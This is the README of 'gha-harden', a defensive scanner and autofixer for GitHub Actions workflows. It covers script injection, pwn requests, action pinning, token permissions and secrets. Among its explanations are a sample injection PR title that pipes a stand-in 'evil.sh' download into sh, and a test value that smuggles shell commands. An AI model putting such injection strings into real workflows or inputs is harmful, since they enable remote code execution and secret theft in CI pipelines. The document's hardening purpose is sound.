# gha-workflow-hardener

[![CI](https://github.com/DaveyD347/gha-workflow-hardener/actions/workflows/ci.yml/badge.svg)](https://github.com/DaveyD347/gha-workflow-hardener/actions/workflows/ci.yml)
![Python](https://img.shields.io/badge/python-3.11%2B-blue)
![License](https://img.shields.io/badge/license-MIT-green)

**`gha-harden`** finds and fixes the GitHub Actions mistakes that turn a CI pipeline into an attack path: actions referenced by movable tags, `pull_request_target` workflows that run fork code with secrets, PR titles expanded straight into shell scripts, and tokens with far more permission than the job needs.

It doesn't stop at reporting. `gha-harden fix` rewrites the workflow for you, pinning actions to commit SHAs, moving untrusted values into environment variables and adding a read-only `permissions:` block, while keeping your comments and formatting intact.

![gha-harden output](docs/screenshot.png)

- **17 rules** covering supply chain, script injection, dangerous triggers, token permissions and secrets ([rule reference](docs/rules.md))
- **Autofix** for the six most common problems, shown as a reviewable diff before anything is written
- **Precise locations.** Findings point at the exact line, including the line *inside* a multi-line `run:` block
- **Context-aware severity.** An injection in a `pull_request_target` or `issue_comment` workflow is critical; the same line in a `push` workflow is high
- **Four output formats:** coloured text, JSON, SARIF 2.1.0 (GitHub code scanning) and Markdown (PR comments, job summaries)
- **A GitHub Action** that annotates pull requests, writes a job summary and uploads to the Security tab
- **Inline suppressions with reasons**, a TOML config file, an allowlist for trusted action owners, and CI-friendly exit codes
- Scans workflows (`.github/workflows/*.yml`) and composite or Docker actions (`action.yml`)

## Quick start

```bash
pip install git+https://github.com/DaveyD347/gha-workflow-hardener
cd your-repo
gha-harden                # scan .github/workflows and every action.yml
gha-harden fix            # preview fixes as a diff
gha-harden fix --write    # apply them
```

Or try it on the bundled examples:

```bash
git clone https://github.com/DaveyD347/gha-workflow-hardener
cd gha-workflow-hardener
pip install .
gha-harden examples/insecure       # 33 findings, 6 critical
gha-harden examples/hardened       # the same workflows after hardening: 0 findings
```

## What it catches

| Area | Rules | Why it matters |
|---|---|---|
| **Script injection** | [GHA-INJ-001](docs/rules.md#gha-inj-001), [002](docs/rules.md#gha-inj-002), [003](docs/rules.md#gha-inj-003), [GHA-ENV-001](docs/rules.md#gha-env-001) | `${{ github.event.pull_request.title }}` is pasted into the script *before* the shell runs, so a PR titled `"; curl evil.sh \| sh #` executes. Covers `run:`, `actions/github-script`, composite actions and 35+ attacker-controlled fields (titles, bodies, branch names, commit messages, author names, page names…), including bracket syntax and `toJSON(github.event)` |
| **Pwn requests** | [GHA-PRT-001](docs/rules.md#gha-prt-001), [GHA-ART-001](docs/rules.md#gha-art-001) | `pull_request_target`, `workflow_run` and `issue_comment` run with secrets and a write token. Checking out the PR head (`ref: …head.sha`, `refs/pull/…`, `gh pr checkout`) or consuming the triggering run's artifacts gives that access to any fork |
| **Supply chain** | [GHA-PIN-001](docs/rules.md#gha-pin-001), [GHA-PIN-002](docs/rules.md#gha-pin-002), [GHA-RUN-002](docs/rules.md#gha-run-002) | Tags move. The [tj-actions/changed-files compromise (CVE-2025-30066)](https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-tj-actionschanged-files-cve-2025-30066-and-reviewdogaction-setup-cve-2025-30154) re-pointed every tag at code that dumped CI secrets to the log. Also flags unpinned Docker images, reusable workflows and `curl \| bash` |
| **Token permissions** | [GHA-PERM-001](docs/rules.md#gha-perm-001), [002](docs/rules.md#gha-perm-002), [003](docs/rules.md#gha-perm-003) | No `permissions:` block means the repository default, often read/write everywhere. Also flags `write-all` and write scopes granted to every job at workflow level |
| **Secrets and credentials** | [GHA-SEC-001](docs/rules.md#gha-sec-001), [002](docs/rules.md#gha-sec-002), [003](docs/rules.md#gha-sec-003), [GHA-CRED-001](docs/rules.md#gha-cred-001), [GHA-RUN-001](docs/rules.md#gha-run-001) | `secrets: inherit`, hardcoded tokens (GitHub, AWS, Slack, npm, Stripe, Google, private keys), `toJSON(secrets)`, checkout leaving the token in `.git/config` (ArtiPACKED), and self-hosted runners reachable from fork PRs |

Run `gha-harden rules` to list them all, or `gha-harden explain GHA-PRT-001` for the details, a fixed example and references.

## Autofix

`gha-harden fix` prints a unified diff; add `--write` to apply it, or `--check` to fail CI when a fix is pending.

| Rule | What the fix does |
|---|---|
| GHA-PIN-001 | `uses: actions/checkout@v4` → `uses: actions/checkout@11bd719…683 # v4`. SHAs come from `git ls-remote` against the action's repository (no token, no API rate limit). The tag stays as a comment so Dependabot and Renovate keep proposing updates |
| GHA-INJ-001/002/003 | Moves each untrusted expression into the step's `env:` and rewrites the code to use it, quoted correctly for the language and the quoting context it sits in (see below) |
| GHA-PERM-001 | Adds `permissions: contents: read` above `jobs:` |
| GHA-CRED-001 | Adds `persist-credentials: false` to `actions/checkout`, unless a later step in the job pushes |

The injection rewrite understands where the expression sits:

| Before | After |
|---|---|
| `echo "Title: ${{ github.event.issue.title }}"` | `echo "Title: ${ISSUE_TITLE}"` |
| `echo '${{ github.event.issue.title }}'` | `echo "${ISSUE_TITLE}"` |
| `echo 'Title: ${{ github.event.issue.title }} end'` | `echo 'Title: '"${ISSUE_TITLE}"' end'` |
| `git tag v${{ inputs.version }}` | `git tag v"${INPUT_VERSION}"` |
| `Write-Host "${{ github.head_ref }}"` (pwsh, or any Windows runner) | `Write-Host "$env:HEAD_REF"` |
| ``const t = `PR: ${{ github.event.pull_request.title }}` `` (github-script) | ``const t = `PR: ${process.env.PR_TITLE}` `` |

Variable names never collide with existing workflow, job or step `env` keys, or with variables the script already uses. An existing `env` entry for the same expression is reused.

**Safety.** Edits are applied to the original text line by line, never by re-serialising the YAML, so comments, key order, quoting and blank lines survive. Each fixed file is parsed and scanned again before it is accepted; if the result isn't valid YAML or the targeted findings didn't go down, the file is left untouched and the reason is printed. Cases that need a human (folded `>` scalars, `shell: python`, an expression inside a single-quoted PowerShell string, an action with no ref) are reported as `skip:` lines. The test suite runs every rewritten shell line in bash with a hostile value (`"; touch pwned; $(…)` and backticks) and asserts nothing executes.

Offline or air-gapped? Pass `--pin-file pins.json` (a map of `"owner/repo@ref": "<sha>"`) with `--offline`, or `--no-pin` to skip pinning. For GitHub Enterprise Server use `--server https://ghe.example.com`.

## How it works

```
 workflow / action.yml ──► YAML composer ──► positioned model ──► rules ──► text / JSON / SARIF / Markdown
                           (keeps line,      (triggers, jobs,       │
                            column, style)    steps, shells)        └──► fixer ──► line edits ──► re-parse + re-scan ──► diff / write
```

1. **Parse with positions.** `yamlsrc.py` uses PyYAML's composer instead of `safe_load` and converts nodes into `dict`/`list`/`str` subclasses that remember their line, column and scalar style. Scalars stay strings, which also avoids the YAML 1.1 trap where the key `on:` loads as `True`.
2. **Model.** `model.py` normalises the three forms of `on:`, jobs, steps, reusable-workflow calls, `runs-on` labels and the effective shell for each step. Composite actions become a pseudo-job so every step rule applies to them too.
3. **Understand expressions.** `expressions.py` extracts `${{ }}` blocks, finds every context reference (dot, `['bracket']` and `[0]` syntax, inside function calls), and matches them against a catalogue of attacker-controlled fields. A parent object such as `toJSON(github.event.pull_request)` counts as tainted; `github.event.pull_request.number` does not.
4. **Check.** Each rule is a small generator over the model (`rules/`). Severity depends on context, for example the workflow's triggers.
5. **Fix.** `fixer.py` plans line-level edits, applies them bottom-up, and verifies the result as described above.

## GitHub Action

```yaml
name: Workflow security
on:
  pull_request:
    paths: [".github/**", "**/action.yml", "**/action.yaml"]
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  gha-harden:
    runs-on: ubuntu-latest
    permissions:
      contents: read
      security-events: write # only needed for upload-sarif
    steps:
      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1
        with:
          persist-credentials: false
      - uses: DaveyD347/gha-workflow-hardener@v1.0.0 # pin to the release commit SHA once you've reviewed it
        with:
          fail-on: high
          upload-sarif: true
```

| Input | Default | Description |
|---|---|---|
| `path` | `.` | Directories or files to scan, comma or newline separated |
| `fail-on` | `high` | Fail when a finding is at or above `low`, `medium`, `high`, `critical`; `none` never fails |
| `skip-rules` / `rules` | | Comma-separated rule IDs to skip, or to run exclusively |
| `exclude` | | Comma-separated globs or directory names to skip |
| `config` | | Path to a config file (default: `.gha-harden.toml` if present) |
| `sarif-file` | `gha-harden-results.sarif` | Where SARIF is written |
| `upload-sarif` | `false` | Upload to code scanning (needs `security-events: write`) |
| `python-version` | | Install a specific Python first (the runner's `python3` is used otherwise) |

Outputs: `findings`, `critical`, `high`, `medium`, `low`, `sarif-file`. Findings appear as PR annotations and a Markdown job summary. The Action eats its own cooking: every input reaches the script through `env:`, and every action it uses is SHA-pinned. This repository's CI runs it against its own workflows and fails on any finding.

## CLI reference

```
gha-harden [scan] [PATH ...]  [-f text|json|sarif|markdown] [-o FILE] [--sarif-file FILE]
                              [--fail-on none|low|medium|high|critical] [--skip RULES] [--only RULES]
                              [--exclude GLOB] [--config FILE | --no-config] [--show-suppressed]
                              [--github] [--no-color]
gha-harden fix [PATH ...]     [--write] [--check] [--no-pin] [--offline] [--pin-file JSON] [--server URL]
                              [--skip RULES] [--only RULES] [--exclude GLOB] [--config FILE]
gha-harden rules [-f text|json|markdown]
gha-harden explain RULE_ID
```

A directory is searched for `.github/workflows/*.yml|yaml` and `action.yml|yaml` files (skipping `node_modules`, `.git` and similar). If it contains neither, every YAML file in it that looks like a workflow is scanned.

Exit codes: `0` clean (or below `--fail-on`), `1` findings at or above `--fail-on` (or `fix --check` would change something), `2` parse or usage errors. The default `--fail-on` is `low`.

## Suppressions and configuration

Silence a finding with a comment on the same line or the line above, ideally with a reason:

```yaml
      - run: echo "${{ github.event.issue.title }}" # gha-harden: ignore GHA-INJ-001 title is validated by the previous step

      # gha-harden: ignore GHA-PIN-001 internal action, pinned by branch protection
      - uses: my-org/internal-action@v3
```

Suppressed findings still appear in JSON, in SARIF (as `suppressions`) and with `--show-suppressed`, so they stay auditable. Settings that apply to the whole repository go in `.gha-harden.toml` (see [`.gha-harden.example.toml`](.gha-harden.example.toml)):

```toml
fail-on = "high"
skip = ["GHA-PIN-002"]
exclude = ["testdata"]

[severity]
"GHA-CRED-001" = "medium"

[pinning]
allow = ["my-org/*"]   # owners you trust to reference by tag
```

## Sample output

The [`docs/`](docs) folder holds the output for [`examples/insecure`](examples/insecure) in every format: [text](docs/sample-output.txt), [Markdown](docs/sample-report.md), [JSON](docs/sample-report.json), [SARIF](docs/sample-report.sarif) and the [autofix diff](docs/sample-fix.diff). [`examples/hardened`](examples/hardened) shows the same workflows written safely.

## Development

```bash
pip install -e ".[dev]"
pytest              # 186 tests
ruff check . && ruff format --check .
python scripts/gen_rules_doc.py   # regenerate docs/rules.md after changing a rule
```

Adding a rule means writing a generator in `src/gha_hardener/rules/`, decorating it with `@rule(...)` metadata, and adding positive and negative cases to `tests/test_rules.py`.

## Limitations

- Static analysis only. It can't see values set at runtime (`steps.*.outputs`, `env` written to `$GITHUB_ENV`) that may carry untrusted data, so treat a clean report as "no known patterns", not "safe".
- `GHA-PRT-001` recognises the common ways to fetch PR code; a custom `git` invocation through a script file won't be seen.
- A job-level `if:` guard (e.g. requiring a maintainer label) reduces the risk of a pwn request but is not treated as a mitigation, because labels and approvals are frequently bypassable.

## References

- GitHub Docs: [Security hardening for GitHub Actions](https://docs.github.com/en/actions/security-for-github-actions/security-guides/security-hardening-for-github-actions)
- GitHub Security Lab: [Preventing pwn requests](https://securitylab.github.com/resources/github-actions-preventing-pwn-requests/), [Untrusted input](https://securitylab.github.com/resources/github-actions-untrusted-input/)
- CISA: [tj-actions/changed-files supply chain compromise](https://www.cisa.gov/news-events/alerts/2025/03/18/supply-chain-compromise-third-party-tj-actionschanged-files-cve-2025-30066-and-reviewdogaction-setup-cve-2025-30154)
- Palo Alto Unit 42: [ArtiPACKED, tokens leaked through build artifacts](https://unit42.paloaltonetworks.com/github-repo-artifacts-leak-tokens/)

## License

MIT
